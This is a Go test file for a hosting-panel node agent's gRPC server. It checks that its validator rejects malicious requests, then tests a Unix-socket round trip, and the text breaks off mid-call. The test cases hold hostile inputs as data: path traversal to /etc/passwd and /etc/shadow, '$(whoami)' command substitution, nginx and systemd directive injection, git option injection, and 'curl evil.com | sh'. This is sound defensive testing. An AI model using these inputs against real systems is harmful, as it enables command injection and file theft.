package server_test

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"errors"
	"io"
	"math/big"
	"net"
	"os"
	"path/filepath"
	"sync/atomic"
	"testing"
	"time"

	agentv1 "github.com/hosting-panel/hosting-panel/gen/agent/v1"
	"github.com/hosting-panel/hosting-panel/internal/agent/server"
	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/credentials/insecure"
	"google.golang.org/grpc/status"
)

// --- Recording fake dependencies for unit & transport tests ---

type fakeHostManager struct {
	calls atomic.Int64
}

func (f *fakeHostManager) GetHostInfo(_ context.Context, _ *agentv1.GetHostInfoRequest) (*agentv1.GetHostInfoResponse, error) {
	f.calls.Add(1)
	return &agentv1.GetHostInfoResponse{
		Hostname:      "node-01",
		OsId:          "ubuntu",
		OsVersionId:   "24.04",
		Arch:          "amd64",
		CgroupVersion: 2,
		CpuCores:      4,
		AgentVersion:  "0.1.0-test",
	}, nil
}

func (f *fakeHostManager) EnsureAppUser(_ context.Context, req *agentv1.EnsureAppUserRequest) (*agentv1.EnsureAppUserResponse, error) {
	f.calls.Add(1)
	return &agentv1.EnsureAppUserResponse{
		Username:    "app_" + req.GetShortId(),
		GroupName:   "app_" + req.GetShortId(),
		Uid:         2001,
		Gid:         2001,
		AppDir:      "/srv/apps/" + req.GetAppId(),
		ReleasesDir: "/srv/apps/" + req.GetAppId() + "/releases",
		SharedDir:   "/srv/apps/" + req.GetAppId() + "/shared",
		LogsDir:     "/srv/apps/" + req.GetAppId() + "/logs",
	}, nil
}

func (f *fakeHostManager) StageRelease(_ context.Context, req *agentv1.StageReleaseRequest) (*agentv1.StageReleaseResponse, error) {
	f.calls.Add(1)
	return &agentv1.StageReleaseResponse{
		ReleaseDir:        "/srv/apps/" + req.GetAppId() + "/releases/" + req.GetReleaseId(),
		ResolvedCommitSha: "deadbeef1234567890",
		SizeBytes:         4096,
	}, nil
}

func (f *fakeHostManager) WriteSecretsFile(_ context.Context, req *agentv1.WriteSecretsFileRequest) (*agentv1.WriteSecretsFileResponse, error) {
	f.calls.Add(1)
	return &agentv1.WriteSecretsFileResponse{
		Path:     "/etc/platform/secrets/" + req.GetAppId() + ".env",
		Sha256:   "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
		FileMode: 0o640,
		KeyCount: int32(len(req.GetEnv())),
	}, nil
}

func (f *fakeHostManager) AtomicCutover(_ context.Context, req *agentv1.AtomicCutoverRequest) (*agentv1.AtomicCutoverResponse, error) {
	f.calls.Add(1)
	return &agentv1.AtomicCutoverResponse{
		ActiveReleaseDir:       req.GetTargetReleaseDir(),
		PreviousReleaseDir:     "/srv/apps/" + req.GetAppId() + "/releases/rel-000",
		NginxConfigPath:        "/etc/nginx/conf.d/platform-managed/" + req.GetAppId() + ".conf",
		CutoverCompletedUnixMs: time.Now().UnixMilli(),
	}, nil
}

type fakeExecRunner struct {
	calls  atomic.Int64
	chunks []*agentv1.BuildLogChunk
}

func (f *fakeExecRunner) RunBuild(_ context.Context, _ *agentv1.RunBuildRequest, emit func(*agentv1.BuildLogChunk) error) error {
	f.calls.Add(1)
	for _, chunk := range f.chunks {
		if err := emit(chunk); err != nil {
			return err
		}
	}
	return nil
}

type fakeSystemdBackend struct {
	calls atomic.Int64
}

func (f *fakeSystemdBackend) ApplyServiceUnit(_ context.Context, req *agentv1.ApplyServiceUnitRequest) (*agentv1.ApplyServiceUnitResponse, error) {
	f.calls.Add(1)
	return &agentv1.ApplyServiceUnitResponse{
		UnitName:    req.GetUnitName(),
		UnitPath:    "/etc/systemd/system/" + req.GetUnitName(),
		ActiveState: "active",
		SubState:    "running",
	}, nil
}

func (f *fakeSystemdBackend) ManageProcess(_ context.Context, req *agentv1.ManageProcessRequest) (*agentv1.ManageProcessResponse, error) {
	f.calls.Add(1)
	return &agentv1.ManageProcessResponse{
		UnitName:    req.GetUnitName(),
		Status:      agentv1.ProcessStatus_PROCESS_STATUS_ACTIVE,
		ActiveState: "active",
		SubState:    "running",
		MainPid:     12345,
	}, nil
}

type fakeNginxManager struct {
	calls atomic.Int64
}

func (f *fakeNginxManager) StageAndValidateNginx(_ context.Context, req *agentv1.StageAndValidateNginxRequest) (*agentv1.StageAndValidateNginxResponse, error) {
	f.calls.Add(1)
	return &agentv1.StageAndValidateNginxResponse{
		StagedPath:       "/etc/nginx/conf.d/platform-staged/" + req.GetAppId() + ".conf",
		Valid:            true,
		ValidationOutput: "syntax is ok",
	}, nil
}

func (f *fakeNginxManager) RemoveNginxSite(_ context.Context, req *agentv1.RemoveNginxSiteRequest) (*agentv1.RemoveNginxSiteResponse, error) {
	f.calls.Add(1)
	return &agentv1.RemoveNginxSiteResponse{
		Removed:    true,
		ConfigPath: "/etc/nginx/conf.d/platform-managed/" + req.GetAppId() + ".conf",
	}, nil
}

type fakeCgroupReader struct {
	calls atomic.Int64
}

func (f *fakeCgroupReader) GetMetrics(_ context.Context, _ *agentv1.GetMetricsRequest) (*agentv1.GetMetricsResponse, error) {
	f.calls.Add(1)
	return &agentv1.GetMetricsResponse{
		CpuUsageUsec:       50000,
		MemoryCurrentBytes: 64 * 1024 * 1024,
		MemoryMaxBytes:     512 * 1024 * 1024,
		PidsCurrent:        8,
		ActiveState:        "active",
		SubState:           "running",
		CollectedAtUnixMs:  time.Now().UnixMilli(),
	}, nil
}

type fakeHealthProber struct {
	calls atomic.Int64
}

func (f *fakeHealthProber) RunHealthProbe(_ context.Context, _ *agentv1.RunHealthProbeRequest) (*agentv1.RunHealthProbeResponse, error) {
	f.calls.Add(1)
	return &agentv1.RunHealthProbeResponse{
		Healthy:         true,
		StatusCode:      200,
		LatencyMs:       4,
		Message:         "ok",
		CheckedAtUnixMs: time.Now().UnixMilli(),
	}, nil
}

type fakeLogStreamer struct {
	calls  atomic.Int64
	chunks []*agentv1.LogChunk
}

func (f *fakeLogStreamer) StreamLogs(_ context.Context, _ *agentv1.StreamLogsRequest, emit func(*agentv1.LogChunk) error) error {
	f.calls.Add(1)
	for _, chunk := range f.chunks {
		if err := emit(chunk); err != nil {
			return err
		}
	}
	return nil
}

type fakeDriftDetector struct {
	calls atomic.Int64
}

func (f *fakeDriftDetector) CheckDrift(_ context.Context, _ *agentv1.CheckDriftRequest) (*agentv1.CheckDriftResponse, error) {
	f.calls.Add(1)
	return &agentv1.CheckDriftResponse{
		Drifted:         false,
		CheckedAtUnixMs: time.Now().UnixMilli(),
	}, nil
}

func newFakeDeps() (server.Dependencies, func() int64) {
	host := &fakeHostManager{}
	execR := &fakeExecRunner{
		chunks: []*agentv1.BuildLogChunk{
			{Stream: "stdout", Data: []byte("step 1: fetching deps\n"), TimestampUnixMs: 1001},
			{Stream: "stdout", Data: []byte("step 2: compiling binary\n"), TimestampUnixMs: 1002},
			{Stream: "stderr", Data: []byte("warn: unused flag\n"), TimestampUnixMs: 1003},
			{Stream: "stdout", Data: []byte("step 3: done\n"), TimestampUnixMs: 1004, Done: true, ExitCode: 0},
		},
	}
	sysd := &fakeSystemdBackend{}
	ng := &fakeNginxManager{}
	cg := &fakeCgroupReader{}
	hp := &fakeHealthProber{}
	ls := &fakeLogStreamer{
		chunks: []*agentv1.LogChunk{
			{TimestampUnixMs: 2001, Source: agentv1.LogSource_LOG_SOURCE_JOURNALD, Stream: "stdout", Line: "server listening on :10080", UnitName: "app-myapp.service"},
			{TimestampUnixMs: 2002, Source: agentv1.LogSource_LOG_SOURCE_JOURNALD, Stream: "stdout", Line: "GET /healthz 200", UnitName: "app-myapp.service"},
		},
	}
	dd := &fakeDriftDetector{}

	deps := server.Dependencies{
		Host:    host,
		Exec:    execR,
		Systemd: sysd,
		Nginx:   ng,
		Cgroup:  cg,
		Probe:   hp,
		Logs:    ls,
		Drift:   dd,
	}
	totalCalls := func() int64 {
		return host.calls.Load() + execR.calls.Load() + sysd.calls.Load() +
			ng.calls.Load() + cg.calls.Load() + hp.calls.Load() +
			ls.calls.Load() + dd.calls.Load()
	}
	return deps, totalCalls
}

func validCgroupLimits() *agentv1.CgroupLimits {
	return &agentv1.CgroupLimits{
		CpuQuotaPercent: 100,
		MemoryHighMb:    450,
		MemoryMaxMb:     512,
		TasksMax:        128,
		OomPolicy:       "kill",
	}
}

// --- Test 1: Review Focus #3 — Schema Validator Rejects All Malicious Inputs ---

func TestValidatorRejectsMaliciousInputs(t *testing.T) {
	deps, totalCalls := newFakeDeps()
	srv := server.New(deps)
	ctx := context.Background()

	type testCase struct {
		name string
		call func() error
	}

	cases := []testCase{
		// Invalid app_id
		{
			name: "app_id path traversal",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "../root", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id shell semicolon",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "app;rm", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id spaces",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "my app", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id uppercase",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "MyApp01", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id too short",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "ab", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id too long",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "a12345678901234567890123456789012", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id empty",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "", ShortId: "a1b2c3"})
				return err
			},
		},
		{
			name: "app_id command substitution",
			call: func() error {
				_, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "$(whoami)", ShortId: "a1b2c3"})
				return err
			},
		},

		// Domain injection
		{
			name: "domain newline directive injection",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"a.com\nlisten 80"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain carriage return injection",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"a.com\rlisten 80"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain semicolon injection",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"evil.com;return 200;"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain path traversal",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"../etc/passwd"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain double quote injection",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{`a"b.example.com`},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain NUL byte",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"a\x00.example.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain invalid wildcard TLD",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"*.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "domain invalid RFC 1123 leading hyphen",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"-bad.example.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
				})
				return err
			},
		},
		{
			name: "nginx extra header injection",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:        "myapp-1",
					ReleaseId:    "rel-001",
					ServerNames:  []string{"*.example.com"},
					Upstream:     &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
					ExtraHeaders: map[string]string{"X-Test": "ok;\nreturn 500;"},
				})
				return err
			},
		},

		// Env key / value injection
		{
			name: "env key semicolon",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"FOO;BAR": "val"},
				})
				return err
			},
		},
		{
			name: "env key equals and newline",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"PATH=x\nY=z": "val"},
				})
				return err
			},
		},
		{
			name: "env key lowercase rejected",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"lower_key": "val"},
				})
				return err
			},
		},
		{
			name: "env value newline injection",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"API_KEY": "secret\nEVIL=1"},
				})
				return err
			},
		},
		{
			name: "env value carriage return injection",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"API_KEY": "secret\rEVIL=1"},
				})
				return err
			},
		},
		{
			name: "env value NUL byte injection",
			call: func() error {
				_, err := srv.WriteSecretsFile(ctx, &agentv1.WriteSecretsFileRequest{
					AppId: "myapp-1",
					Env:   map[string]string{"API_KEY": "secret\x00tail"},
				})
				return err
			},
		},

		// Out-of-range ports
		{
			name: "apply service unit port below managed pool (80)",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       80,
					Limits:     validCgroupLimits(),
				})
				return err
			},
		},
		{
			name: "apply service unit port above managed pool (70000)",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       70000,
					Limits:     validCgroupLimits(),
				})
				return err
			},
		},
		{
			name: "nginx upstream HTTP port below pool (80)",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"app.example.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 80},
				})
				return err
			},
		},
		{
			name: "nginx upstream HTTP port above pool (60001)",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"app.example.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 60001},
				})
				return err
			},
		},

		// Invalid cgroup limits
		{
			name: "cgroup MemoryMax zero",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       10080,
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 100, MemoryHighMb: 0, MemoryMaxMb: 0, TasksMax: 64},
				})
				return err
			},
		},
		{
			name: "cgroup MemoryMax negative",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       10080,
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 100, MemoryHighMb: 0, MemoryMaxMb: -512, TasksMax: 64},
				})
				return err
			},
		},
		{
			name: "cgroup MemoryHigh greater than MemoryMax",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       10080,
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 100, MemoryHighMb: 600, MemoryMaxMb: 512, TasksMax: 64},
				})
				return err
			},
		},
		{
			name: "cgroup TasksMax zero",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       10080,
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 100, MemoryHighMb: 256, MemoryMaxMb: 512, TasksMax: 0},
				})
				return err
			},
		},
		{
			name: "cgroup CPUQuota zero",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js"},
					Port:       10080,
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 0, MemoryHighMb: 256, MemoryMaxMb: 512, TasksMax: 64},
				})
				return err
			},
		},

		// Invalid release / path / command arguments
		{
			name: "atomic cutover target path traversal",
			call: func() error {
				_, err := srv.AtomicCutover(ctx, &agentv1.AtomicCutoverRequest{
					AppId:            "myapp-1",
					ReleaseId:        "rel-001",
					TargetReleaseDir: "/srv/apps/myapp-1/releases/../../etc",
				})
				return err
			},
		},
		{
			name: "atomic cutover NUL byte in staged nginx path",
			call: func() error {
				_, err := srv.AtomicCutover(ctx, &agentv1.AtomicCutoverRequest{
					AppId:            "myapp-1",
					ReleaseId:        "rel-001",
					TargetReleaseDir: "/srv/apps/myapp-1/releases/rel-001",
					StagedNginxPath:  "/etc/nginx/staged/app\x00.conf",
				})
				return err
			},
		},
		{
			name: "stage release empty release_id",
			call: func() error {
				_, err := srv.StageRelease(ctx, &agentv1.StageReleaseRequest{
					AppId:      "myapp-1",
					ReleaseId:  "",
					SourceType: agentv1.ReleaseSourceType_RELEASE_SOURCE_TYPE_GIT,
					GitUrl:     "https://github.com/example/repo.git",
				})
				return err
			},
		},
		{
			name: "stage release traversal release_id",
			call: func() error {
				_, err := srv.StageRelease(ctx, &agentv1.StageReleaseRequest{
					AppId:      "myapp-1",
					ReleaseId:  "../evil",
					SourceType: agentv1.ReleaseSourceType_RELEASE_SOURCE_TYPE_GIT,
					GitUrl:     "https://github.com/example/repo.git",
				})
				return err
			},
		},
		{
			name: "stage release git option injection",
			call: func() error {
				_, err := srv.StageRelease(ctx, &agentv1.StageReleaseRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					SourceType: agentv1.ReleaseSourceType_RELEASE_SOURCE_TYPE_GIT,
					GitUrl:     "--upload-pack=id",
				})
				return err
			},
		},
		{
			name: "apply service unit shell wrapper sh -c rejected",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/bin/sh", "-c", "node server.js"},
					Port:       10080,
					Limits:     validCgroupLimits(),
				})
				return err
			},
		},
		{
			name: "apply service unit newline in exec_start arg rejected",
			call: func() error {
				_, err := srv.ApplyServiceUnit(ctx, &agentv1.ApplyServiceUnitRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					UnitName:   "app-myapp-1.service",
					Username:   "app_a1b2c3",
					GroupName:  "app_a1b2c3",
					WorkingDir: "/srv/apps/myapp-1/current",
					ExecStart:  []string{"/usr/bin/node", "server.js\nExecStartPost=/bin/evil"},
					Port:       10080,
					Limits:     validCgroupLimits(),
				})
				return err
			},
		},
		{
			name: "manage process unspecified action",
			call: func() error {
				_, err := srv.ManageProcess(ctx, &agentv1.ManageProcessRequest{
					AppId:    "myapp-1",
					UnitName: "app-myapp-1.service",
					Action:   agentv1.ProcessAction_PROCESS_ACTION_UNSPECIFIED,
				})
				return err
			},
		},
		{
			name: "run health probe unspecified type",
			call: func() error {
				_, err := srv.RunHealthProbe(ctx, &agentv1.RunHealthProbeRequest{
					AppId:     "myapp-1",
					ProbeType: agentv1.ProbeType_PROBE_TYPE_UNSPECIFIED,
				})
				return err
			},
		},
		{
			name: "check drift path traversal in managed asset",
			call: func() error {
				_, err := srv.CheckDrift(ctx, &agentv1.CheckDriftRequest{
					AppId: "myapp-1",
					Assets: []*agentv1.ManagedAsset{
						{AssetType: "secrets_env", Path: "/etc/platform/secrets/../../etc/shadow"},
					},
				})
				return err
			},
		},
		{
			name: "run build shell wrapper sh -c rejected",
			call: func() error {
				return srv.RunBuild(&agentv1.RunBuildRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					ReleaseDir: "/srv/apps/myapp-1/releases/rel-001",
					Command:    []string{"/bin/sh", "-c", "curl evil.com | sh"},
				}, nil)
			},
		},
		{
			name: "run build invalid cgroup memory_high > memory_max rejected",
			call: func() error {
				return srv.RunBuild(&agentv1.RunBuildRequest{
					AppId:      "myapp-1",
					ReleaseId:  "rel-001",
					ReleaseDir: "/srv/apps/myapp-1/releases/rel-001",
					Command:    []string{"/usr/bin/go", "build", "."},
					Limits:     &agentv1.CgroupLimits{CpuQuotaPercent: 100, MemoryHighMb: 1024, MemoryMaxMb: 512, TasksMax: 64},
				}, nil)
			},
		},
		{
			name: "stream logs unspecified source rejected",
			call: func() error {
				return srv.StreamLogs(&agentv1.StreamLogsRequest{
					AppId:    "myapp-1",
					UnitName: "app-myapp-1.service",
					Source:   agentv1.LogSource_LOG_SOURCE_UNSPECIFIED,
				}, nil)
			},
		},
		{
			name: "nginx tls cert path with space rejected",
			call: func() error {
				_, err := srv.StageAndValidateNginx(ctx, &agentv1.StageAndValidateNginxRequest{
					AppId:       "myapp-1",
					ReleaseId:   "rel-001",
					ServerNames: []string{"app.example.com"},
					Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
					TlsEnabled:  true,
					TlsCertPath: "/etc/ssl/cert.pem extra",
					TlsKeyPath:  "/etc/ssl/key.pem",
				})
				return err
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := tc.call()
			if err == nil {
				t.Fatalf("expected InvalidArgument error, got nil")
			}
			if got := status.Code(err); got != codes.InvalidArgument {
				t.Fatalf("expected codes.InvalidArgument, got %v (err=%v)", got, err)
			}
		})
	}

	if calls := totalCalls(); calls != 0 {
		t.Fatalf("expected 0 backend invocations on rejected inputs, got %d", calls)
	}
}

// --- Test 2: Unix Socket 0660 + Full gRPC Round-Trip + Ordered Streaming Build & Logs ---

func TestUnixSocketGRPCRoundTripAndStreamingBuild(t *testing.T) {
	deps, _ := newFakeDeps()
	srv := server.New(deps)

	sockPath := filepath.Join(t.TempDir(), "agent.sock")

	// Pre-create a stale Unix socket to verify safe stale socket cleanup.
	staleLn, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatalf("create stale unix socket: %v", err)
	}
	// Detach file descriptor without removing socket path by duplicating or closing?
	// Note: Go's UnixListener.Close() unlinks the socket by default unless SetUnlinkOnClose(false).
	staleLn.(*net.UnixListener).SetUnlinkOnClose(false)
	if err := staleLn.Close(); err != nil {
		t.Fatalf("close stale listener: %v", err)
	}
	if _, err := os.Lstat(sockPath); err != nil {
		t.Fatalf("expected stale socket to remain on disk: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	readyCh := make(chan server.BoundAddresses, 1)
	errCh := make(chan error, 1)
	go func() {
		errCh <- server.ListenAndServe(ctx, server.ServerConfig{
			UnixSocketPath: sockPath,
			OnReady: func(addrs server.BoundAddresses) {
				readyCh <- addrs
			},
		}, srv)
	}()

	select {
	case addrs := <-readyCh:
		if addrs.UnixSocketPath != sockPath {
			t.Fatalf("unexpected bound unix socket path: %q", addrs.UnixSocketPath)
		}
	case err := <-errCh:
		t.Fatalf("ListenAndServe exited early: %v", err)
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for Unix socket server readiness")
	}

	// Verify exact 0660 permissions on the Unix domain socket.
	fi, err := os.Stat(sockPath)
	if err != nil {
		t.Fatalf("stat unix socket: %v", err)
	}
	if gotMode := fi.Mode().Perm(); gotMode != 0o660 {
		t.Fatalf("expected socket mode 0660, got %04o", gotMode)
	}

	conn, err := grpc.NewClient(
		"unix://"+sockPath,
		grpc.WithTransportCredentials(insecure.NewCredentials()),
	)
	if err != nil {
		t.Fatalf("grpc.NewClient(unix): %v", err)
	}
	defer conn.Close()

	client := agentv1.NewNodeAgentServiceClient(conn)
	callCtx, callCancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer callCancel()

	// 1. GetHostInfo
	hostResp, err := client.GetHostInfo(callCtx, &agentv1.GetHostInfoRequest{})
	if err != nil {
		t.Fatalf("GetHostInfo: %v", err)
	}
	if hostResp.GetHostname() != "node-01" || hostResp.GetCgroupVersion() != 2 {
		t.Fatalf("unexpected GetHostInfo response: %+v", hostResp)
	}

	// 2. EnsureAppUser
	userResp, err := client.EnsureAppUser(callCtx, &agentv1.EnsureAppUserRequest{
		AppId:   "myapp-1",
		ShortId: "a1b2c3",
	})
	if err != nil {
		t.Fatalf("EnsureAppUser: %v", err)
	}
	if userResp.GetUsername() != "app_a1b2c3" {
		t.Fatalf("unexpected EnsureAppUser response: %+v", userResp)
	}

	// 3. StageRelease
	stageResp, err := client.StageRelease(callCtx, &agentv1.StageReleaseRequest{
		AppId:      "myapp-1",
		ReleaseId:  "rel-001",
		SourceType: agentv1.ReleaseSourceType_RELEASE_SOURCE_TYPE_GIT,
		GitUrl:     "https://github.com/example/myapp.git",
		GitRef:     "main",
	})
	if err != nil {
		t.Fatalf("StageRelease: %v", err)
	}
	if stageResp.GetReleaseDir() != "/srv/apps/myapp-1/releases/rel-001" {
		t.Fatalf("unexpected StageRelease response: %+v", stageResp)
	}

	// 4. WriteSecretsFile
	secResp, err := client.WriteSecretsFile(callCtx, &agentv1.WriteSecretsFileRequest{
		AppId:   "myapp-1",
		ShortId: "a1b2c3",
		Uid:     2001,
		Gid:     2001,
		Env: map[string]string{
			"DATABASE_URL": "postgres://user:p@ss$1@127.0.0.1:5432/app",
			"NODE_ENV":     "production",
		},
	})
	if err != nil {
